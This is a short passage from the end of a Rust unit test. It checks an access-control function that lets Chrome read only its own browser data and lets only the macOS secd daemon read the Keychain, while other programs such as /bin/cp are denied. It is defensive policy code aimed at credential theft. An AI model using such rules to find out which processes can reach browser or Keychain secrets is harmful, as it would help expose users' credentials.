        assert!(may_read(chrome, "Google Chrome") && !may_read(chrome, "Firefox"));
        assert!(may_read(Path::new("/usr/libexec/secd"), "Keychain") && !may_read(Path::new("/bin/cp"), "Keychain"));
    }
}
